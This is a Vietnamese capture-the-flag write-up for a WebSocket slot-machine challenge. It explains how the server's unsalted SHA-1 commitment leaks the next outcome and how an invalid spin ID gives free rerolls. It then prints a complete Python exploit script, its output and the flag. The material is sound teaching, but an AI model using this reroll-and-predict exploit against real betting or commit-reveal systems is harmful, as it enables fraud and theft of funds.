# Fair Gambling

![image](https://hackmd.io/_uploads/ByExXOtvfx.png)
![image](https://hackmd.io/_uploads/BJEW7uYvMx.png)

### Recon

**Stack:**
- Bun 1 + TS, single-file `server.ts`, không framework, không database, toàn bộ state nằm trong `Map` in-memory (`users`, `spins`)
![image](https://hackmd.io/_uploads/ryoS7OtvMl.png)
- Docker: `oven/bun:1`, port 80
![image](https://hackmd.io/_uploads/rkDDQ_tvMg.png)
- `index.html`: toàn bộ logic game chạy server-side qua WebSocket `/ws`
- Identity = cookie `userid` 
- Lần đầu xuất hiện tự động đăng ký `user` với `$1.000`, handler upgrade ws đọc cookie hoặc sinh `id` mới (nó không set cookie được), nên client có thể tự cung cấp `id` của mình
![image](https://hackmd.io/_uploads/Bku5Q_FPzl.png)
**Data**

| Hằng số | Giá trị |
| -------- | -------- | 
| START_CASH        | $1.000                                                                 |
| SPIN_COST         | $25                                                                    |
| FLAG_COST         | $1.000.000 |
| STREAK_MULTIPLIER | 3 → win thứ n trả `payout × 3^(n−1)` miễn là streak còn; thua là reset |

**Symbol** (trọng lượng mỗi reel trên 1000, payout khi ra triple):

| Symbol | Trọng lượng | Payout | P(triple) |
|---|---|---|---|
| 🍒 cherry | 500 | $50 | 12,5% |
| 🍋 lemon | 260 | $100 | 1,76% |
| 🍇 grape | 130 | $250 | 0,22% |
| 🍉 melon | 60 | $1.000 | 0,0216% |
| 🔔 bell | 20 | $5.000 | 0,0008% |
| ⭐ star | 5 | $20.000 | 0,0000125% |
| 💎 diamond | 25 | $100.000 | 0,0015625% |

**Protocol** (JSON qua `wss://…/ws`):
- Khi mở kết nối, server push `state` (cash, streak, các cost, bảng symbol đầy đủ) **kèm `next: {sid, hash}`**
![image](https://hackmd.io/_uploads/H1bhNdtvfe.png)
- client gửi `{"type":"spin","sid":…}` → `revealed` (bị trừ tiền), `discarded` (`sid` lạ — miễn phí), hoặc `rejected` (không đủ tiền)
![image](https://hackmd.io/_uploads/HyJ1HuFvGl.png)
![image](https://hackmd.io/_uploads/S1hkH_Kvfx.png)
- client gửi `{"type":"redeem"}` → nhận flag nếu cash ≥ $1M
![image](https://hackmd.io/_uploads/SJg4SOtPzl.png)

### Vuln

#### commit-reveal bị đảo ngược -> leak `preimage` trước khi thanh toán

- toàn bộ không gian kết quả là 7³ = **343 chuỗi**. Hash là `SHA-1(emoji×3)` thuần, không salt, không server seed, không nonce theo user, deterministic cho tất cả mọi người

```ts
hash: await sha1(emojis.join(""))
```

- precompute 343 hash (hoặc chỉ 7 triple thắng) thì `next.hash` không còn là commitment nữa, nó là bản reveal plaintext của kết quả tiếp theo
- biết trước spin mình sắp trả $25 có thắng hay không trước khi tiêu một xu, ở đây reveal hiệu dụng diễn ra trước cả cược

#### `sid` không hợp lệ = reroll miễn phí

```ts!
if (!current || current.userid !== ws.data.userid) {
  // An invalid SID deliberately discards a prepared result without charging the user.
  discardPreparedSpins(ws.data.userid);
  send(ws, { type: "spin", status: "discarded",
             message: "Spin expired. Prepared a replacement.",
             next: await prepareSpin(ws.data.userid) });
  return;
}
```

- gửi `{"type":"spin","sid":"x"}` thì sẽ server bỏ spin đã chuẩn bị và mint spin mới, không trừ $25, không reset streak, không rate-limit. 
- fail open trên idempotency key biến nó thành primitive reroll.

### Kill Chain

1. connect `wss://…/ws` với cookie `userid` mới → nhận `state` + precommit `next.{sid, hash}`
2. so sánh `next.hash` với `sha1("🍒🍒🍒")`
3. **không khớp** → gửi `sid` rác → server discard + prepare lại miễn phí → về 2
4. **khớp** → gửi `sid` thật → trừ $25, thắng `50 × 3^(streak−1)`, streak++
5. lặp 3–4 đến khi đủ 10 win liên tiếp → cash = $1.476.950
6. `{"type":"redeem"}` → **flag**

### Exploit

```python
#!/usr/bin/env python3
"""Fair Gambling exploit.
Bug: server pre-commits next spin and leaks SHA1(emojis) before charging.
Invalid SID discards a prepared spin for free -> reroll until cherry triple.
10 consecutive cherry wins x streak multiplier 3^(n-1) -> $1,476,950 >= $1M flag.
"""
import asyncio, hashlib, json, sys, uuid
import websockets

URL = "wss://fair-gambling-fee61a3f42f64577-global.challs.brunnerne.xyz/ws"
USERID = str(uuid.uuid4())
FLAG_COST = 1_000_000

CHERRY = "🍒"
CHERRY_HASH = hashlib.sha1((CHERRY * 3).encode()).hexdigest()

# all winning triples for reference
SYMBOLS = ["🍒", "🍋", "🍇", "🍉", "🔔", "⭐", "💎"]
WIN_HASHES = {hashlib.sha1((s * 3).encode()).hexdigest(): s for s in SYMBOLS}


async def main():
    headers = {"Cookie": f"userid={USERID}"}
    conn = websockets.connect(URL, additional_headers=headers)
    async with conn as ws:
        cash, streak, wins, spins = None, 0, 0, 0
        while True:
            msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=60))
            t = msg.get("type")
            if t == "state":
                cash = msg["cash"]
                nxt = msg["next"]
                print(f"[*] connected userid={USERID[:8]}... cash=${cash:,}")
            elif t == "spin":
                if msg["status"] == "revealed":
                    cash = msg["cash"]; streak = msg["streak"]; wins += 1
                    print(f"[+] win #{wins} streak={streak} cash=${cash:,}")
                nxt = msg["next"]
            elif t == "flag":
                print(f"\n[FLAG] {msg['flag']}")
                return
            elif t == "error":
                print(f"[!] error: {msg['message']}")
                return
            else:
                print(f"[?] {msg}")
                return

            if cash is not None and cash >= FLAG_COST:
                print("[*] cash >= $1M, redeeming...")
                await ws.send(json.dumps({"type": "redeem"}))
                continue

            spins += 1
            if nxt["hash"] == CHERRY_HASH:
                await ws.send(json.dumps({"type": "spin", "sid": nxt["sid"]}))
            else:
                # free reroll: invalid sid discards prepared spin without charge
                await ws.send(json.dumps({"type": "spin", "sid": "x"}))


if __name__ == "__main__":
    asyncio.run(main())
```

Output (dạng):

```
[*] connected userid=9f8629b5... cash=$1,000
[+] win #1 streak=1 cash=$1,025
[+] win #2 streak=2 cash=$1,150
...
[+] win #9 streak=9 cash=$492,825
[+] win #10 streak=10 cash=$1,476,950
[*] cash >= $1M, redeeming...
[FLAG] brunner{l3ts_g0_g4mbl1ng}
```

### Flag
```
brunner{l3ts_g0_g4mbl1ng}
```